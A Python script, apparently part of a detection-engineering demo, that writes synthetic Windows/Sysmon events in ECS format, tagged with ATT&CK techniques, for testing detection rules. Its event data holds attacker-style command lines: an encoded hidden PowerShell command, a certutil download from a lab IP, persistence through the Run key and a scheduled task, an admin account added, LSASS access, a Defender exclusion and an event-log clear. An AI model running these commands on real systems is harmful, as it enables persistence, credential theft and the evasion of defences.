#!/usr/bin/env python3
"""Gera eventos ECS de EXEMPLO (seed) para demonstrar o fluxo de detecção sem um cluster real.

ATENÇÃO: estes eventos são sintéticos, criados à mão para a demonstração. NÃO são telemetria
real de uma VM. Servem para exercitar a lógica das regras e ilustrar o relatório de cobertura.

Uso:  python3 demo/seed_events.py
Saída: demo/sample-events.ndjson
"""
from __future__ import annotations
import datetime as dt
import json
import pathlib

OUT = pathlib.Path(__file__).resolve().parent / "sample-events.ndjson"

BASE = dt.datetime(2026, 12, 3, 18, 20, 0, tzinfo=dt.timezone.utc)
HOST = "VITIMA01"


def ts(offset_s: int) -> str:
    return (BASE + dt.timedelta(seconds=offset_s)).strftime("%Y-%m-%dT%H:%M:%S.000Z")


# Cada evento marca a técnica de origem em `_demo_technique` só para o relatório da demo.
EVENTS: list[dict] = [
    # --- benign noise (não deve gerar alerta) ---
    {"@timestamp": ts(0), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "explorer.exe", "command_line": "C:\\Windows\\explorer.exe",
                 "parent": {"name": "userinit.exe"}}, "_demo_technique": "benign"},
    {"@timestamp": ts(5), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "chrome.exe", "command_line": "\"C:\\Program Files\\Google\\Chrome\\chrome.exe\"",
                 "parent": {"name": "explorer.exe"}}, "_demo_technique": "benign"},
    {"@timestamp": ts(8), "host": {"name": HOST}, "event": {"code": "13", "category": "registry"},
     "registry": {"path": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Steam",
                  "data": {"strings": ["C:\\Program Files (x86)\\Steam\\steam.exe"]}},
     "_demo_technique": "benign"},

    # --- T1059.001 PowerShell EncodedCommand ---
    {"@timestamp": ts(11), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "powershell.exe",
                 "command_line": "powershell.exe -NoP -W Hidden -Exec Bypass -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA",
                 "parent": {"name": "cmd.exe"}}, "_demo_technique": "T1059.001"},

    # --- T1087.001 Discovery (alvo de hunting, não de regra fechada) ---
    {"@timestamp": ts(40), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "net.exe", "command_line": "net user", "parent": {"name": "cmd.exe"}},
     "_demo_technique": "T1087.001"},

    # --- T1105 certutil download ---
    {"@timestamp": ts(65), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "certutil.exe",
                 "command_line": "certutil.exe -urlcache -split -f http://192.168.56.20:8000/ethlab-payload.txt C:\\Users\\Public\\p.txt",
                 "parent": {"name": "cmd.exe"}}, "_demo_technique": "T1105"},

    # --- T1547.001 Run key ---
    {"@timestamp": ts(93), "host": {"name": HOST}, "event": {"code": "13", "category": "registry"},
     "registry": {"path": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\ETHLabUpdater",
                  "data": {"strings": ["C:\\Users\\Public\\ethlab.exe"]}},
     "_demo_technique": "T1547.001"},

    # --- T1053.005 scheduled task ---
    {"@timestamp": ts(122), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "schtasks.exe",
                 "command_line": "schtasks /create /tn ETHLab\\Updater /tr notepad.exe /sc onlogon /ru SYSTEM /f",
                 "parent": {"name": "cmd.exe"}}, "_demo_technique": "T1053.005"},

    # --- T1136.001 conta local criada (4720) + adicionada a admin (4732) ---
    {"@timestamp": ts(151), "host": {"name": HOST}, "winlog": {"computer_name": HOST,
     "event_data": {"TargetUserName": "ethlab_svc"}}, "event": {"code": "4720"},
     "_demo_technique": "T1136.001"},
    {"@timestamp": ts(156), "host": {"name": HOST}, "winlog": {"computer_name": HOST,
     "event_data": {"TargetUserName": "Administrators", "MemberName": "ethlab_svc"}},
     "event": {"code": "4732"}, "_demo_technique": "T1136.001"},

    # --- T1003.001 LSASS access (Sysmon EID 10) ---
    {"@timestamp": ts(180), "host": {"name": HOST}, "event": {"code": "10"},
     "process": {"name": "rundll32.exe"},
     "winlog": {"event_data": {"TargetImage": "C:\\Windows\\System32\\lsass.exe",
                               "GrantedAccess": "0x1410",
                               "SourceImage": "C:\\Windows\\System32\\rundll32.exe"}},
     "_demo_technique": "T1003.001"},

    # --- T1562.001 Defender exclusion ---
    {"@timestamp": ts(208), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "powershell.exe",
                 "command_line": "powershell.exe -NoP -Command Add-MpPreference -ExclusionPath C:\\Users\\Public\\ETHLab",
                 "parent": {"name": "cmd.exe"}}, "_demo_technique": "T1562.001"},

    # --- T1070.001 clear event log ---
    {"@timestamp": ts(238), "host": {"name": HOST}, "event": {"code": "1", "category": "process"},
     "process": {"name": "wevtutil.exe", "command_line": "wevtutil.exe cl Application",
                 "parent": {"name": "cmd.exe"}}, "_demo_technique": "T1070.001"},
]


def main() -> None:
    with OUT.open("w", encoding="utf-8") as fh:
        for e in EVENTS:
            fh.write(json.dumps(e, ensure_ascii=False) + "\n")
    print(f"{len(EVENTS)} eventos de exemplo escritos em {OUT.name}")


if __name__ == "__main__":
    main()
